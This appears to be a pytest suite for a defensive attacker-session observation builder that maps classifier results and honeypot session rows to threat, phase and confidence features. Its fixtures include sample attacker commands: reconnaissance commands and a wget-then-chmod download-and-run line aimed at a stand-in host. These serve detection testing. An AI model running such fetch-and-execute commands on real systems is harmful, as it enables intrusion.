"""Phase 11: the Observation Builder over real Phase 9 result dicts (D-095 to D-101).

The dicts come from the Phase 9 ``build_*_result`` helpers, so they are exactly what
``ClassifierRouter.classify(...).to_dict()`` produces. Standard library only; runs in .venv."""
import copy
import math

import pytest

from ai_core.classifier.result import (ClassificationMetadata, FailureCategory, FallbackReason, RuleEvidence,
                                       build_failed_result, build_fallback_result, build_model_result)
from ai_core.observations import (ObservationBuilder, ObservationInputError, SessionMemory, decode, encode,
                                  interpret_classification)
from ai_core.observations.builder import MODEL_THRESHOLD
from ai_core.observations.features import (AttackerProfile as AP, BehavioralRisk as BR, EngagementDepth as ED,
                                           ModelConfidence as MC, SessionPhase as SP, ThreatTier as TT)
from tests.classifier_fakes import prediction

SID = "a4f790093695"
MD = ClassificationMetadata(command_count_total=6, full_session_rule="section0-v1")
T0 = "2026-11-04T03:41:37.886019Z"


def row(count=6, last="2026-11-04T03:46:43.901656Z", text="whoami id uname -a pwd cat /etc/os-release ls -la",
        sid=SID, start=T0, **extra):
    r = {"session_id": sid, "command_count": count, "full_session": text, "full_session_rule": "section0-v1",
         "started_at_utc": start, "last_activity_at_utc": last, "status": "active"}
    r.update(extra)
    return r


def model(sid=SID, evidence=(), **probs):
    pred = prediction({k.replace("_", " "): v for k, v in probs.items()}, default=0.02)
    return build_model_result(session_id=sid, metadata=MD, prediction=pred, latency_ms=1.0,
                              rule_evidence=evidence, rule_set_version="cdp-rules-v1@test" if evidence else None).to_dict()


def rules(*labels, sid=SID):
    ev = [RuleEvidence(f"R-TST-{i:03d}", 1, l, "x") for i, l in enumerate(labels, 1)]
    return build_fallback_result(session_id=sid, metadata=MD, reason=FallbackReason.MODEL_RUNTIME_MISSING,
                                 rule_evidence=ev, rule_set_version="cdp-rules-v1@test", latency_ms=1.0).to_dict()


def failed(sid=SID):
    return build_failed_result(session_id=sid, metadata=MD, category=FailureCategory.FALLBACK_UNAVAILABLE,
                               latency_ms=1.0, fallback_reason=FallbackReason.MODEL_RUNTIME_MISSING,
                               preprocessing_version="section0-v1").to_dict()


def invalid_input():
    return build_failed_result(session_id=None, metadata=None, category=FailureCategory.INVALID_INPUT,
                               latency_ms=0.1, failure_detail="session_id_invalid").to_dict()


B = ObservationBuilder(id_factory=lambda: "00000000-0000-4000-8000-000000000000", clock=lambda: T0)


def feats(result):
    return result.observation.features


def test_model_threshold_matches_the_classifier():
    from ai_core.classifier import THRESHOLD
    assert MODEL_THRESHOLD == THRESHOLD


# ---- model results --------------------------------------------------------------------------------

def test_recon_session_medium_threat_high_confidence():
    r = B.build(row(), model(Discovery=0.99, Harmless=0.9))
    f = feats(r)
    assert (f.threat_tier, f.session_phase, f.model_confidence) == (TT.MEDIUM, SP.RECON, MC.HIGH)
    assert r.derivation.threat_risk == pytest.approx(0.495) and r.derivation.confidence_lowest_predicted == 0.9
    assert r.derivation.active_labels == ("Discovery", "Harmless")


def test_threat_and_confidence_are_separate():
    high_threat_low_conf = feats(B.build(row(), model(Impact=0.75, Harmless=0.55)))
    assert (high_threat_low_conf.threat_tier, high_threat_low_conf.model_confidence) == (TT.HIGH, MC.LOW)
    low_threat_high_conf = feats(B.build(row(), model(Harmless=0.99)))
    assert (low_threat_high_conf.threat_tier, low_threat_high_conf.model_confidence) == (TT.LOW, MC.HIGH)


def test_harmless_only_is_an_ordinary_label_with_low_threat():
    r = B.build(row(), model(Harmless=0.98))
    assert feats(r).threat_tier is TT.LOW and r.derivation.classification_available
    assert feats(r).session_phase is SP.RECON and r.derivation.phase_source == "default_recon"
    assert r.memory.last_reliable_phase is None and r.memory.last_reliable_tier is TT.LOW


def test_multilabel_phase_and_threat():
    r = B.build(row(), model(Discovery=0.9, Execution=0.8, Persistence=0.6, Harmless=0.7))
    # phase: most advanced label wins; threat: max(0.5*0.9, 0.8*0.8, 1.0*0.6) = 0.64 -> MEDIUM
    assert feats(r).session_phase is SP.PERSIST and feats(r).threat_tier is TT.MEDIUM
    assert r.derivation.threat_risk == pytest.approx(0.64)
    assert feats(r).model_confidence is MC.LOW          # lowest predicted 0.6 < 0.7
    assert feats(B.build(row(), model(Discovery=0.9, Persistence=0.7))).threat_tier is TT.HIGH


def test_other_only_preserves_previous_phase():
    mem = SessionMemory(last_reliable_phase=SP.EXPLOIT, last_reliable_tier=TT.HIGH)
    r = B.build(row(), model(Other=0.8), mem)
    assert feats(r).session_phase is SP.EXPLOIT and r.derivation.phase_source == "carried_forward"
    assert feats(r).threat_tier is TT.MEDIUM            # 0.4 x 0.8 = 0.32, computed (not carried)


@pytest.mark.parametrize("evidence", [(), (RuleEvidence("R-TST-001", 1, "Persistence", "x"),)])
def test_model_uncertain_keeps_scores_for_threat_but_low_confidence(evidence):
    d = model(evidence=evidence, Persistence=0.45)
    assert d["status"] == "uncertain" and d["predicted_labels"] == []
    r = B.build(row(), d, SessionMemory(last_reliable_phase=SP.RECON))
    f = feats(r)
    assert (f.threat_tier, f.session_phase, f.model_confidence) == (TT.MEDIUM, SP.RECON, MC.LOW)
    assert r.derivation.classification_available and r.derivation.active_labels == ()
    assert r.memory.last_reliable_tier is TT.MEDIUM


# ---- rule fallback --------------------------------------------------------------------------------

def test_rule_fallback_uses_label_presence_and_low_confidence():
    r = B.build(row(), rules("Discovery", "Execution"))
    f = feats(r)
    assert (f.threat_tier, f.session_phase, f.model_confidence) == (TT.HIGH, SP.EXPLOIT, MC.LOW)
    assert r.derivation.threat_source == "rule_labels" and r.derivation.threat_risk == 0.8
    assert r.memory == SessionMemory(SP.EXPLOIT, TT.HIGH)
    assert feats(B.build(row(), rules("Discovery"))).threat_tier is TT.MEDIUM


# ---- no usable classification (D-101) -------------------------------------------------------------

@pytest.mark.parametrize("cls,reason", [
    (None, "classification_none"),
    (rules(), "classification_fallback_uncertain"),        # no rule matched
    (failed(), "classification_failed"),
    (invalid_input(), "classification_failed"),
])
def test_unknown_classification_is_explicit_and_never_harmless(cls, reason):
    r = B.build(row(), cls)
    f = feats(r)
    assert not r.derivation.classification_available and r.derivation.classification_reason == reason
    assert reason in r.derivation.reason_codes
    assert (f.threat_tier, f.session_phase, f.model_confidence) == (TT.MEDIUM, SP.RECON, MC.LOW)
    assert r.derivation.active_labels == () and "Harmless" not in repr(r.derivation.to_dict())
    assert r.memory == SessionMemory()


def test_unknown_classification_carries_the_last_reliable_values():
    mem = SessionMemory()
    r1 = B.build(row(), rules("Persistence"), mem)
    r2 = B.build(row(), failed(), r1.memory)
    assert (feats(r2).threat_tier, feats(r2).session_phase) == (TT.HIGH, SP.PERSIST)
    assert r2.derivation.threat_source == "carried_forward" and r2.memory == r1.memory
    r3 = B.build(row(), model(Harmless=0.97), r2.memory)        # Harmless-only: phase carried, threat recomputed
    assert (feats(r3).threat_tier, feats(r3).session_phase) == (TT.LOW, SP.PERSIST)


def _broken(**changes):
    d = model(Discovery=0.9)
    for k, v in changes.items():
        if v is KeyError:
            del d[k]
        else:
            d[k] = v
    return d


@pytest.mark.parametrize("bad", [
    "not a dict", ["list"], 42, {},
    _broken(schema_version="1.0"), _broken(schema_version=1.1), _broken(scores=KeyError),
    _broken(method="gpt"), _broken(status="degraded"), _broken(score_type="rule_score"),
    _broken(session_id="someone-else"), _broken(session_id=None), _broken(threshold=0.6), _broken(threshold=True),
    _broken(predicted_labels=["Discovery", "Discovery"]), _broken(predicted_labels=["Nope"]),
    _broken(predicted_labels=["Execution"]), _broken(predicted_labels=[]), _broken(predicted_labels="Discovery"),
    _broken(scores={"Discovery": 0.9}),
    _broken(scores={**model(Discovery=0.9)["scores"], "Harmless": math.nan}),
    _broken(scores={**model(Discovery=0.9)["scores"], "Harmless": 1.5}),
    _broken(scores={**model(Discovery=0.9)["scores"], "Harmless": True}),
    {**rules("Discovery"), "predicted_labels": ["Discovery", "Harmless"]},
    {**rules("Discovery"), "scores": {**rules("Discovery")["scores"], "Discovery": 0.7}},
    {**rules("Discovery"), "score_type": "model_probability"},
    {**rules(), "predicted_labels": ["Discovery"]},
    {**failed(), "predicted_labels": ["Discovery"]},
    {**failed(), "method": "distilbert"},
])
def test_malformed_or_inconsistent_results_are_invalid_not_a_crash(bad):
    view = interpret_classification(bad, SID)
    assert not view.available and view.reason == "classification_invalid"
    r = B.build(row(), bad)
    assert feats(r).threat_tier is TT.MEDIUM and feats(r).model_confidence is MC.LOW
    assert r.derivation.classification_reason == "classification_invalid"


def test_builder_does_not_modify_its_inputs():
    cls, r = model(Discovery=0.9), row()
    before = copy.deepcopy((cls, r))
    B.build(r, cls)
    assert (cls, r) == before


# ---- session behaviour ----------------------------------------------------------------------------

def test_behaviour_profile_depth_from_the_session_row():
    r = B.build(row(count=6, last="2026-11-04T03:41:41.886019Z",
                    text="cd /tmp wget http//example.invalid/x.sh chmod x x.sh"), None)
    f = feats(r)
    assert (f.attacker_profile, f.behavioral_risk, f.engagement_depth) == (AP.AUTOMATED, BR.RISKY, ED.SHALLOW)
    assert "behavior_attempted_B-DL-001" in r.derivation.reason_codes
    assert r.derivation.behavior["attempted"] is True


def test_zero_duration_and_missing_timestamps():
    zero = B.build(row(count=3, last=T0), None)
    assert (feats(zero).attacker_profile, feats(zero).engagement_depth) == (AP.HUMAN, ED.SHALLOW)
    assert "profile_rate_undefined" in zero.derivation.reason_codes and zero.derivation.duration_us == 0
    missing = B.build(row(count=50, start=None, last=None), None)
    assert (feats(missing).attacker_profile, feats(missing).engagement_depth) == (AP.HUMAN, ED.SHALLOW)
    assert {"profile_rate_undefined", "depth_duration_unknown"} <= set(missing.derivation.reason_codes)


def test_session_without_commands():
    r = B.build(row(count=0, text=""), None)
    assert feats(r).behavioral_risk is BR.SAFE and feats(r).attacker_profile is AP.HUMAN
    assert B.build(row(count=0, text=None, full_session_rule=None), None).state_id == r.state_id


@pytest.mark.parametrize("bad", [
    "row", None, {"command_count": 1}, row(sid=""), row(sid="has space"), row(sid="x" * 129), row(sid=7),
    row(count=-1), row(count=True), row(count=None), row(count=1.0), row(text=5), row(full_session_rule="other-v9"),
])
def test_structurally_invalid_session_rows_raise(bad):
    with pytest.raises(ObservationInputError):
        B.build(bad, None)


def test_invalid_memory_raises():
    with pytest.raises(ObservationInputError):
        B.build(row(), None, memory={"last_reliable_phase": "RECON"})
    with pytest.raises(TypeError):
        SessionMemory(last_reliable_phase="RECON")


# ---- output records -------------------------------------------------------------------------------

def test_observation_is_exactly_the_phase0_record():
    r = B.build(row(), model(Discovery=0.9))
    d = r.observation.to_dict()
    assert set(d) == {"schema_version", "session_id", "observation_id", "created_at", "state_id", "features"}
    assert d["schema_version"] == "1.0" and d["session_id"] == SID and d["created_at"] == T0
    assert d["state_id"] == encode(r.features) and decode(d["state_id"]) == r.features
    assert set(d["features"]) == {"threat_tier", "session_phase", "attacker_profile", "behavioral_risk",
                                  "engagement_depth", "model_confidence"}


def test_build_is_deterministic_with_injected_ids_and_clock():
    a = B.build(row(), model(Discovery=0.9, Execution=0.6))
    b = B.build(row(), model(Discovery=0.9, Execution=0.6))
    assert a.observation == b.observation
    da, db = a.derivation.to_dict(), b.derivation.to_dict()
    da.pop("classification_id"), db.pop("classification_id")       # Phase 9 assigns a fresh UUID per call
    assert da == db


def test_default_ids_are_uuid4_and_times_are_utc():
    import uuid
    r = ObservationBuilder().build(row(), None)
    assert uuid.UUID(r.observation.observation_id).version == 4
    assert r.observation.created_at.endswith("Z")
